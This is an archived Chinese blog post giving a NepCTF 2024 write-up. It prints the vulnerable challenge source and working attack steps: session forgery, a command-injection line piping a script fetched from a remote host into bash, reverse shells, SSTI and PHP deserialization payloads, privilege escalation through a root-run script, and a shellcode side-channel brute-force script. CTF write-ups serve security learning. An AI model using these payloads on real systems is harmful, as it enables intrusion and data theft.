---
title: 初零·b10g~🥝
author: Chu0
blog_name: 初零·b10g
blog_url: https://bowuchuling.github.io/
source_url: https://bowuchuling.github.io/%E7%AC%94%E8%AE%B0%E5%9B%BE/%E8%B9%A6%E8%B9%A6%E7%82%B8%E5%BC%B9%EF%BC%88boom_it%EF%BC%89.html
published_at: '2024-09-23'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: '初零·b10g~🥝 | 初零·b10g~🥝 const GLOBAL_CONFIG = { root: ''/'', algolia: undefined, localSearch: {"path":"/search.xml","preload":true,"languages":{"hits_empty":"找不到您查询...'
license: 版权归原作者所有
content_hash: sha256:dbbcb839f728ba13af4ad4b8ce4af60378649997002768f2aab4b49c357762a8
---

> **原文标题**：初零·b10g~🥝
> **作者 / 博客**：Chu0（[初零·b10g](https://bowuchuling.github.io/)）
> **原文链接**：<https://bowuchuling.github.io/%E7%AC%94%E8%AE%B0%E5%9B%BE/%E8%B9%A6%E8%B9%A6%E7%82%B8%E5%BC%B9%EF%BC%88boom_it%EF%BC%89.html>
> **发布日期**：2024-09-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

初零·b10g~🥝 | 初零·b10g~🥝

[文章

31](/archives/)[标签

6](/tags/)[分类

8](/categories/)

---

[首页](/)

[文章](javascript:void(0);)

- [归档](/archives/)
- [标签](/tags/)
- [分类](/categories/)

[休闲](javascript:void(0);)

- [八音盒](/life/music/)
- [影院](/life/movies/)
- [游戏](/life/games/)

[社交](javascript:void(0);)

- [留言板](/comments/)
- [友人帐](/social/link/)

[网站](javascript:void(0);)

- [文章统计](/site/echarts/)
- [旧时光](/site/time/)

[个人](javascript:void(0);)

- [唠叨](/personal/bb/)
- [恋爱小屋](/personal/love/)
- [关于](/personal/about/)

[初零·b10g~🥝](/)

[首页](/)

[文章](javascript:void(0);)

- [归档](/archives/)
- [标签](/tags/)
- [分类](/categories/)

[休闲](javascript:void(0);)

- [八音盒](/life/music/)
- [影院](/life/movies/)
- [游戏](/life/games/)

[社交](javascript:void(0);)

- [留言板](/comments/)
- [友人帐](/social/link/)

[网站](javascript:void(0);)

- [文章统计](/site/echarts/)
- [旧时光](/site/time/)

[个人](javascript:void(0);)

- [唠叨](/personal/bb/)
- [恋爱小屋](/personal/love/)
- [关于](/personal/about/)

[PAGE_NAME](javascript:scrollToTop())

搜索

# NepCTF 2024 WriteUp

## 蹦蹦炸弹（boom_it）

PS：find一查靶机就崩，你知道我重启了多少次吗呜呜呜

代码有点多，一点一点看吧

```python
from flask import Flask, render_template, request, session, redirect, url_for
import threading
import random
import string
import datetime
import rsa
from werkzeug.utils import secure_filename
import os
import subprocess

(pubkey, privkey) = rsa.newkeys(2048)

app = Flask(__name__)
app.secret_key = "super_secret_key"

UPLOAD_FOLDER = 'templates/uploads'
ALLOWED_EXTENSIONS = {'png', 'jpg', 'txt'}

app.config['UPLOAD_FOLDER'] = UPLOAD_FOLDER

def allowed_file(filename):
    return '.' in filename and filename.rsplit('.', 1)[1].lower() in ALLOWED_EXTENSIONS

@app.route('/admin', methods=['GET', 'POST'])
def admin():
    if request.method == 'POST':
        username = request.form.get('username')
        password = request.form.get('password')
        if username == 'admin' and password == users.get('admin', {}).get('password'):
            session['admin_logged_in'] = True
            return redirect(url_for('admin_dashboard'))
        else:
            return "Invalid credentials", 401
    return render_template('admin_login.html')

@app.route('/admin/dashboard', methods=['GET', 'POST'])
def admin_dashboard():
    if not session.get('admin_logged_in'):
        return redirect(url_for('admin'))

    if request.method == 'POST':
        if 'file' in request.files:
            file = request.files['file']
        if file.filename == '':
            return 'No selected file'
        filename = file.filename
        file.save(os.path.join(app.config['UPLOAD_FOLDER'], filename))
        return 'File uploaded successfully'

    cmd_output = ""
    if 'cmd' in request.args:
        if os.path.exists("lock.txt"):  # 检查当前目录下是否存在lock.txt
            cmd = request.args.get('cmd')
            try:
                cmd_output = subprocess.check_output(cmd, shell=True).decode('utf-8')
            except Exception as e:
                cmd_output = str(e)
        else:
            cmd_output = "lock.txt not found. Command execution not allowed."
    return render_template('admin_dashboard.html', users=users, cmd_output=cmd_output, active_tab="cmdExecute")

@app.route('/admin/logout')
def admin_logout():
    session.pop('admin_logged_in', None)
    return redirect(url_for('index'))

# Generate random users
def generate_random_users(n):
    users = {}
    for _ in range(n):
        username = ''.join(random.choices(string.ascii_letters + string.digits, k=15))
        password = ''.join(random.choices(string.ascii_letters + string.digits, k=15))
        users[username] = {"password": password, "balance": 2000}
    return users

users = generate_random_users(1000)
users["HRP"] = {"password": "HRP", "balance": 6000}

# Add an admin user with a random password
admin_password = ''.join(random.choices(string.ascii_letters + string.digits, k=15))
users["admin"] = {"password": admin_password, "balance": 0}

flag_price = 10000
flag = admin_password  # The flag is the password of the admin user
mutex = threading.Lock()

@app.route('/')
def index():
    if "username" in session:
        return render_template("index.html", logged_in=True, username=session["username"], balance=users[session["username"]]["balance"])
    return render_template("index.html", logged_in=False)

@app.route('/reset', methods=['GET'])
def reset():
    global users
    users = {}  # Clear all existing users
    users = generate_random_users(1000)
    users["HRP"] = {"password": "HRP", "balance": 6000}
    global admin_password
    admin_password={}
    global flag
    # Add an admin user with a random password
    admin_password = ''.join(random.choices(string.ascii_letters + string.digits, k=15))
    flag=admin_password

    users["admin"] = {"password": admin_password, "balance": 0}

    return redirect(url_for('index'))

@app.route('/login', methods=["POST"])
def login():
    username = request.form.get("username")
    password = request.form.get("password")
    if username in users and users[username]["password"] == password:
        session["username"] = username
        return redirect(url_for('index'))
    return "Invalid credentials", 403

@app.route('/logout')
def logout():
    session.pop("username", None)
    return redirect(url_for('index'))

def log_transfer(sender, receiver, amount):
    def encrypt_data_with_rsa(data, pubkey):
        for _ in range(200):  # Encrypt the data multiple times
            encrypted_data = rsa.encrypt(data.encode(), pubkey)
        return encrypted_data.hex()

    timestamp = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S.%f')

    # Encrypt the amount and timestamp
    encrypted_amount = encrypt_data_with_rsa(str(amount), pubkey)
    encrypted_timestamp = encrypt_data_with_rsa(timestamp, pubkey)

    log_data = f"{encrypted_timestamp} - Transfer from {sender} to {receiver} of encrypted amount {encrypted_amount}\n"

    for _ in range(1):
        log_data += f"Transaction initiated from device: {random.choice(['Mobile', 'Web', 'ATM', 'In-Branch Terminal'])}\n"
        log_data += f"Initiator IP address: {random.choice(['192.168.1.', '10.0.0.', '172.16.0.'])}{random.randint(1, 254)}\n"
        log_data += f"Initiator geolocation: Latitude {random.uniform(-90, 90):.6f}, Longitude {random.uniform(-180, 180):.6f}\n"
        log_data += f"Receiver's last login device: {random.choice(['Mobile', 'Web', 'ATM'])}\n"
        log_data += f"Associated fees: ${random.uniform(0.1, 3.0):.2f}\n"
        log_data += f"Remarks: {random.choice(['Regular transfer', 'Payment for invoice #'+str(random.randint(1000,9999)), 'Refund for transaction #'+str(random.randint(1000,9999))])}\n"
        log_data += "-"*50 + "\n"

    with open('transfer_log.txt', 'a') as f:
        f.write(log_data)

@app.route('/transfer', methods=["POST"])
def transfer():
    if "username" not in session:
        return "Not logged in", 403

    receivers = request.form.getlist("receiver")
    amount = int(request.form.get("amount"))
    if amount <0:
        return "Insufficient funds", 400
    logging_enabled = request.form.get("logs", "false").lower() == "true"

    if session["username"] in receivers:
        return "Cannot transfer to self", 400

    for receiver in receivers:
        if receiver not in users:
            return f"Invalid user {receiver}", 400

    total_amount = amount * len(receivers)
    if users[session["username"]]["balance"] >= total_amount:
        for receiver in receivers:
            if logging_enabled:
                log_transfer(session["username"], receiver, amount)
            mutex.acquire()
            users[session["username"]]["balance"] -= amount
            users[receiver]["balance"] += amount
            mutex.release()
        return redirect(url_for('index'))
    return "Insufficient funds", 400

@app.route('/buy_flag')
def buy_flag():
    if "username" not in session:
        return "Not logged in", 403

    if users[session["username"]]["balance"] >= flag_price:
        users[session["username"]]["balance"] -= flag_price
        return f"Here is your flag: {flag}"
    return "Insufficient funds", 400

@app.route('/get_users', methods=["GET"])
def get_users():
    num = int(request.args.get('num', 1000))
    selected_users = random.sample(list(users.keys()), num)
    return {"users": selected_users}

@app.route('/view_balance/<username>', methods=["GET"])
def view_balance(username):
    if username in users:
        return {"username": username, "balance": users[username]["balance"]}
    return "User not found", 404

@app.route('/force_buy_flag', methods=["POST"])
def force_buy_flag():
    if "username" not in session or session["username"] != "HRP":
        return "Permission denied", 403

    target_user = request.form.get("target_user")
    if target_user not in users:
        return "User not found", 404

    if users[target_user]["balance"] >= flag_price:
        users[target_user]["balance"] -= flag_price
        return f"User {target_user} successfully bought the flag!,"+f"Here is your flag: {flag}"
    return f"User {target_user} does not have sufficient funds", 400

if __name__ == "__main__":
    app.run(host='0.0.0.0',debug=False)
```

登录退出就不看了，admin登陆后有一个命令执行点，但是不知道admin密码，往下看可以知道密码就是要买的flag，但是自己的钱不够，有一个转账功能，肯定是要从别人那里顺钱的，所以基本是要伪造用户。最难绷的是，他这个密钥竟然就是

```ceylon
super_secret_key
```

后面就是简单的session伪造上其他用户给HRP转钱，然后把admin的密码买下，登录上去之后上传一个../../lock.txt，然后cmd反弹shell

flag没权限读，有个pwn文件，感觉是需要这个pwn提权了（但做完发现那个pwn是真的一点用没有）

```dos
ps -aux
```

看到root运行了个什么pwnserver（好像叫这个），然后去/etc/xinetd.d/看下pwnserver的配置文件，当时留的两张图

靶机没有netstat，不过nc一下也能发现他确实就是运行在8888端口的

```apache
nc 127.0.0.1 8888
```

这样就可以激活程序，以root权限运行start.sh，然后回头看start.sh是有编辑权限的，所以把里面的命令改成恶意命令，然后nc触发执行即可

```awk
chmod 777 /home/ctfuser/f*
```

## NepRouter

### NepRouter-狸猫换太子

凭记忆写的wp，但应该差不多，开始被代理折磨了好长时间唔

上来挂上全局fscan梭一波，看到开了几个站点（好像还有个22）

```basic
5000 8080 9999 3306
```

开始5000那个站，似乎就是一个拿id卡片的，不知道有啥用，后面上传卡片得到一个用户，一直都是TEST，和前面输入的id似乎没什么关系，然后用TEST登录站点，可以得到一个router文件

得到一个船新用户

```bash
NepNepIStheBestTeam
```

基本可以判定是要伪造这个，通过抓包可以发现，在注册路由，他是传输了一个TEST的加密字符串

所以就得弄清楚这个id是怎么来的，后面去翻了翻前端，发现是整个集成在上传那个网页里的，所以所幸就把整个网页ctrl s下来，然后本地跑了个NepNepIStheBestTeam的加密字符串出来（直接把前端的TEST改了就行），然后就成功注册，可以用于登录8080端口站点

登录成功界面如上，回头看router，里面是执行了shell命令，所以分号隔断后面执行一个反弹shell命令即可

```awk
;curl http://1.1.1.1/1.html|bash
```

然后就可以拿到shell了，在README.txt可以拿到flag（没想到会在这，提权提到半夜三四点，真服了哇）

### NepRouter-白给

在数据库，但是连接方式有点固定，不这么连会报错

```nginx
mysql -u root -p -h 127.0.0.1
```

执行sql语句在一个secret库里面拿到flag

## NepDouble

```bash
from flask import Flask, request,render_template,render_template_string
from zipfile import ZipFile
import os
import datetime
import hashlib
from jinja2 import Environment, FileSystemLoader

app = Flask(__name__,template_folder='static')
app.config['MAX_CONTENT_LENGTH'] = 1 * 1024 * 1024

UPLOAD_FOLDER = '/app/uploads'
app.config['UPLOAD_FOLDER'] = UPLOAD_FOLDER

if not os.path.exists(UPLOAD_FOLDER):
    os.makedirs(UPLOAD_FOLDER)

template_env = Environment(loader=FileSystemLoader('static'), autoescape=True)

def render_template(template_name, **context):
    template = template_env.get_template(template_name)
    return template.render(**context)

def render_template_string(template_string, **context):
    template = template_env.from_string(template_string)
    return template.render(**context)

@app.route('/', methods=['GET', 'POST'])
def main():
    if request.method != "POST":
        return 'Please use POST method to upload files.'

    try:
        clear_uploads_folder()
        files = request.files.get('tp_file', None)
        if not files:
            return 'No file uploaded.'

        file_size = len(files.read())
        files.seek(0)

        file_extension = files.filename.rsplit('.', 1)[-1].lower()
        if file_extension != 'zip':
            return 'Invalid file type. Please upload a .zip file.'

        timestamp = datetime.datetime.now().strftime('%Y%m%d%H%M%S')
        md5_dir_name = hashlib.md5(timestamp.encode()).hexdigest()
        unzip_folder = os.path.join(app.config['UPLOAD_FOLDER'], md5_dir_name)
        os.makedirs(unzip_folder, exist_ok=True)

        with ZipFile(files) as zip_file:
            zip_file.extractall(path=unzip_folder)

        files_list = []
        for root, dirs, files in os.walk(unzip_folder):
            for file in files:
                print(file)
                file_path = os.path.join(root, file)
                relative_path = os.path.relpath(file_path, app.config['UPLOAD_FOLDER'])
                link = f'<a href="/cat?file={relative_path}">{file}</a>'
                files_list.append(link)

        return render_template_string('<br>'.join(files_list))

    except ValueError:
        return 'Invalid filename.'

    except Exception as e:
        return 'An error occurred. Please check your file and try again.'

@app.route('/cat')
def cat():
    file_path = request.args.get('file')
    if not file_path:
        return 'File path is missing.'

    new_file = os.path.join(app.config['UPLOAD_FOLDER'], file_path)
    if os.path.commonprefix([os.path.abspath(new_file), os.path.abspath(app.config['UPLOAD_FOLDER'])]) != os.path.abspath(app.config['UPLOAD_FOLDER']):
        return 'Invalid file path.'

    if os.path.islink(new_file):
        return 'Symbolic links are not allowed.'

    try:
        filename = file_path.split('/')[-1]
        content = read_large_file(new_file)
        return render_template('test.html',content=content,filename=filename,dates=Exec_date())
    except FileNotFoundError:
        return 'File not found.'
    except IOError as e:
        return f'Error reading file: {str(e)}'

def Exec_date():
    d_res = os.popen('date').read()
    return d_res.split(" ")[-1].strip()+" "+d_res.split(" ")[-3]

def clear_uploads_folder():
    for root, dirs, files in os.walk(app.config['UPLOAD_FOLDER'], topdown=False):
        for file in files:
            os.remove(os.path.join(root, file))
        for dir in dirs:
            os.rmdir(os.path.join(root, dir))

def read_large_file(file_path):
    content = ''
    with open(file_path, 'r') as file:
        for line in file:
            content += line
    return content

if __name__ == '__main__':
    app.run('0.0.0.0',port="8000",debug=False)
```

还是一样，慢慢看，我这里是开始试着上传了个文件，发现只能传zip？然后就跳转到cat，那个文件名一眼不对劲，被渲染了，猜测可能有ssti，然后回来看代码

```python
return render_template_string('<br>'.join(files_list))
```

文件名ssti无疑了，后面就是恶意文件名了

```bash
{{g.__init__.__globals__['__builtins__']['eval']("__import__('os').popen('\143'+'\141'+'\164'+'\40'+'\57'+'\146'+'\52').read()")}}
```

创建一个上面payload的文件，然后用linux压缩一下，然后将文件上传即可

## PHP_MASTER!!

字符串逃逸结合mb_strpos字符位移的那个洞，payload如下

```php
class A{
    public $key;
}

class B
{

    public $b;
}
class C
{

    public $s;

    public $str;
}

$a = new C('1');
$a->str = new B();
$a->str->b = 'phpinfo';
echo(serialize($a))."<br>";
```

拿到字符串之后，用\0空字符替换00增多的漏洞构造字符串逃逸，传字符的时候空字符用%00

```bash
?nep=Nep&nep1=%f0abc%f0abc%f0abc%f0%9f%9fa&c=%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%22;s:3:%22str%22;O:1:%22B%22:1:{s:1:%22b%22;s:7:%22phpinfo%22;}}
```

在phpinfo里面拿到flag

## Always RCE First

<https://forum.butian.net/article/513照着打就行了>

上传用的网上找的脚本

```python
import requests
import json

def zip_to_byte_array(zip_file_path):
    with open(zip_file_path, 'rb') as zip_file:
        return list(zip_file.read())

def upload_package(url, repo_name, package_name, version, extension, package_file_as_bytes):
    upload_request = {
        "repoName": repo_name,
        "name": package_name,
        "version": version,
        "extension": extension,
        "packageFileAsBytes": package_file_as_bytes
    }

    headers = {
        'Content-Type': 'application/json'
    }
    print(upload_request)

    response = requests.post(url, headers=headers, data=json.dumps(upload_request))
    return response

if __name__ == "__main__":
    # Define the parameters
    repo_name = "local"
    package_name = "test"
    version = "1.0.0"
    extension = "zip"
    zip_file_path = "test-1.0.0.zip"

    # Convert the ZIP file to a list of integers (byte array)
    package_file_as_bytes = zip_to_byte_array(zip_file_path)

    # URL to send the request to
    url = "https://neptune-16480.nepctf.lemonprefect.cn/api/package/upload"

    # Upload the package
    response = upload_package(url, repo_name, package_name, version, extension, package_file_as_bytes)

    # Print the response from the server
    print(f"Status Code: {response.status_code}")
    print(f"Response Body: {response.text}")
```

不过本地测试的时候似乎同名压缩包似乎只能打一次？

class文件如下

```java
package artsploit;

import javax.script.ScriptEngine;
import javax.script.ScriptEngineFactory;
import java.io.IOException;
import java.util.List;

public class AwesomeScriptEngineFactory implements ScriptEngineFactory {

    public AwesomeScriptEngineFactory() {
        try {
            Runtime.getRuntime().exec("bash -c {echo,反弹shell的b64}|{base64,-d}|{bash,-i}");
        } catch (IOException e) {
            e.printStackTrace();
        }
    }

    @Override
    public String getEngineName() {
        return null;
    }

    @Override
    public String getEngineVersion() {
        return null;
    }

    @Override
    public List<String> getExtensions() {
        return null;
    }

    @Override
    public List<String> getMimeTypes() {
        return null;
    }

    @Override
    public List<String> getNames() {
        return null;
    }

    @Override
    public String getLanguageName() {
        return null;
    }

    @Override
    public String getLanguageVersion() {
        return null;
    }

    @Override
    public Object getParameter(String key) {
        return null;
    }

    @Override
    public String getMethodCallSyntax(String obj, String m, String... args) {
        return null;
    }

    @Override
    public String getOutputStatement(String toDisplay) {
        return null;
    }

    @Override
    public String getProgram(String... statements) {
        return null;
    }

    @Override
    public ScriptEngine getScriptEngine() {
        return null;
    }
}
```

## NepMagic —— CheckIn

玩游戏拿到flag

## 3DNep

找个在线网站把给的文件打开

<https://products.aspose.app/3d/zh-cn/editor>

直接拖进去就行

然后看到一个正方体

转到底部发现一个汉信码

中国编码app扫码的到flag

## NepBox

父进程监听子进程执行 shellcode，禁用了相关的系统调用导致无法输出 flag，所以将 flag 读入内存后逐位与字典 table 里的字符比较，相等时陷入死循环，通过这个信息来判断当前爆破的 flag 是否正确。参考侧信道 orw，时间盲注 [从一道pwn题看侧信道攻击](https://mrwq.github.io/aggregate-paper/butian/从一道pwn题看侧信道攻击/)

```python
from pwn import *
import time
context(os='linux', arch='amd64', log_level='debug')
context.terminal = ["tmux", "splitw", "-h"]
pwnfile = './NepBox'

table = '-}0123456789abcde'
flag = 'NepCTF{'
# flag = 'NepCTF{61681a51-c75d-404b-b373-76a40931ecdb'

def loginfo(a, b=None):
    if b is None:
        log.info(a)
    else:
        log.info(a + hex(b))

# def debug(content=None):
#     if content is None:
#         gdb.attach(p)
#         pause()
#     else:
#         gdb.attach(p, content)
#         pause()

def pwn():
    global flag
    global table
    for i in range (len(flag), 100):
        for j in table:
            if len(sys.argv) == 2:
                if 'p' in sys.argv[1]:
                    p = process(pwnfile)
                elif 'r' in sys.argv[1]:
                    p = remote('neptune-16109.nepctf.lemonprefect.cn', 443, ssl=True, sni=True, typ="tcp")
            else:
                loginfo("INVALID_PARAMETER")
                sys.exit(1)

            # payload = asm(shellcraft.open('/flag'))
            # payload += asm(shellcraft.read(3, 'rsp', 0x100))
            # print(payload)
            payload = b'H\xb8\x01\x01\x01\x01\x01\x01\x01\x01PH\xb8.gm`f\x01\x01\x01H1\x04$H\x89\xe71\xd21\xf6j\x02X\x0f\x051\xc0j\x03_1\xd2\xb6\x01H\x89\xe6\x0f\x05'
            char = ord(j)
            sc = f'''
                mov al, byte ptr[rsi+{i}]
                cmp al, {char}
                je $-2
                ret
            '''

            payload += asm(sc)

            try:
                p.sendlineafter(' right!', payload)
                start = time.time()
                p.clean(3)
                end = time.time() - start
                loginfo('Delay: ' + str(end) + '\n' + 'Table[j]: ' + str(j))
            except:
                pass
            else:
                if end > 3:
                    flag += j
                    p.close()
                    break

            loginfo(flag)
            p.close()

        if flag[-1]=='}':
            break

pwn()
loginfo('Successfully: ' + flag)
```

---

评论

🐟认真摸鱼中

**Chu0🥝**

Future is now 🍭🍭🍭

[文章

31](/archives/)[标签

6](/tags/)[分类

8](/categories/)

[前往小窝](https://github.com/bowuchuling "前往作者的Github")

通讯录

推荐友人🍔1[晨曦

诶嘿嘿嘿，web佬喔，good brother！](https://chenxi9981.github.io/ "晨曦")

最新文章

[春秋云境 Flarum](/posts/chunqiu_Flarum.html "春秋云境 Flarum")2024-09-23

[春秋云境 Privilege](/posts/chunqiu_Privilege.html "春秋云境 Privilege")2024-09-22

[春秋云境 Delivery](/posts/chunqiu_Delivery.html "春秋云境 Delivery")2024-09-22

小站资讯

文章数目 :

31

本站总字数 :

6.1w

本站访客数 :

本站总访问量 :

最后更新时间 :

格言🧬

再看看那个光点，它就在这里，这是家园，这是我们 —— 你所爱的每一个人，你认识的一个人，你听说过的每一个人，曾经有过的每一个人，都在它上面度过他们的一生✨

[点击开启星辰之旅](https://stellarium.org/)

猜你想看💡

- [魔改指南](/posts/eec9786.html)[网址导航](/box/nav/)
- [我的朋友](/social/link/)[留点什么](/comments/)
- [关于作者](/personal/about/)[文章归档](/archives/)
- [文章分类](/categories/)[文章标签](/tags/)
- [我的画廊](/box/Gallery/)[我的唠叨](/personal/bb/)
- [建设进程](/site/time/)[网站统计](/site/census/)

推荐友链⌛

**©2022-2024****By Chu0🥝**

0%

搜索

数据库加载中

---

[复制](javascript:rmf.copySelect();)[百度搜索](javascript:window.open("https://www.baidu.com/s?wd="+window.getSelection().toString());window.location.reload();)

[转到链接](javascript:window.open(window.getSelection().toString());window.location.reload();)

[粘贴](javascript:rmf.paste())

[空降评论](#post-comment)[复制本文地址](javascript:rmf.copyWordsLink())

[新窗口打开](javascript:rmf.openWithNewTab())[转到链接](javascript:rmf.open())[复制链接](javascript:rmf.copyLink())

[保存图片](javascript:rmf.saveAs())[在新窗口打开](javascript:rmf.openWithNewTab())[复制图片链接](javascript:rmf.copyLink())

[随便逛逛](javascript:randomPost())[昼夜切换](javascript:switchNightMode();)[关于博客](/personal/about/)[美化设置](javascript:toggleWinbox();)[切换全屏](javascript:rmf.fullScreen();)[打印页面](javascript:window.print();)
